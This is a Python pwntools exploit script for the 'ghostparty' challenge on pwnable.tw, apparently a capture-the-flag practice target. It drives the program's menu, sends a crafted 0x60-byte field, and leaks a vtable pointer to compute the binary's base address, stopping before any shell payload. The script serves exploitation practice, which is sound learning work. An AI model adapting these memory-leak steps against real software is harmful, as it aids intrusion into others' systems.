#!/usr/bin/env python3
from pwn import *
from sys import argv
import enum
binary = ELF('ghostparty', checksec=0)
libc = ELF('libc_64.so.6', checksec=0)
if len(argv) >= 2 and argv[1] == '-r':
  p = remote('chall.pwnable.tw', 10401)
else:
  p = process('./ghostparty', env={'LD_PRELOAD': 'libc_64.so.6'})
s = lambda x, r="" : \
  p.sendafter(r, x) if r else p.send(x)
sl = lambda x, r="" : \
  p.sendlineafter(r, x) if r else p.sendline(x)

class Ghost(enum.Enum):
  WEREWOLF = 1
  DEVIL = enum.auto()
  ZOMBIE = enum.auto()
  SKULL = enum.auto()
  MUMMY = enum.auto()
  DULLAHAN = enum.auto()
  VAMPIRE = enum.auto()
  YUKI = enum.auto()
  KASA = enum.auto()
  ALAN = enum.auto()

def ghost_add(name, age, message, ghost: Ghost, *args):
  log.info(f'ghost_add({str(ghost)})')
  sl(b'1', b'Your choice :')
  sl(name.encode(), b':')
  sl(str(age).encode(), b':')
  sl(message.encode(), b':')
  sl(str(ghost.value).encode(), b':')
  for arg in args:
    sl(str(arg).encode(), b':')

def ghost_info(index):
  sl(b'2', b'Your choice :')
  sl(str(index).encode(), b':')
  p.recvuntil(b'>-----GHOST INFO-----<\n')
  return b''.join([p.recvline() for _ in range(4)])

def ghost_parade():
  sl(b'3', b'Your choice :')
  p.recvuntil(b'>----Night Parade of One Hundred Demons----<\n')
  return p.recvuntil(b'>----Night Parade of One Hundred Demons----<\n')

def ghost_remove(index):
  sl(b'4', b'Your choice :')
  sl(str(index).encode(), b':')

def ghost_exit():
  sl(b'5', b'Your choice :')

ghost_add('A', 1, 'B', Ghost.VAMPIRE, b'A'*0x60, 3)
ghost_add('B', 1, 'B', Ghost.WEREWOLF, 1, 1)
vtable_leak = int.from_bytes(ghost_info(0).split(b'\n')[-2].lstrip(b'Blood : '), 'little')
# leak - Werewolf_vtable @ .data.rel.ro+0x210b98
base_addr = vtable_leak-0x210b98
log.info(f'vtable_leak: {hex(vtable_leak)}')
log.info(f'base_addr: {hex(base_addr)}')

p.interactive()

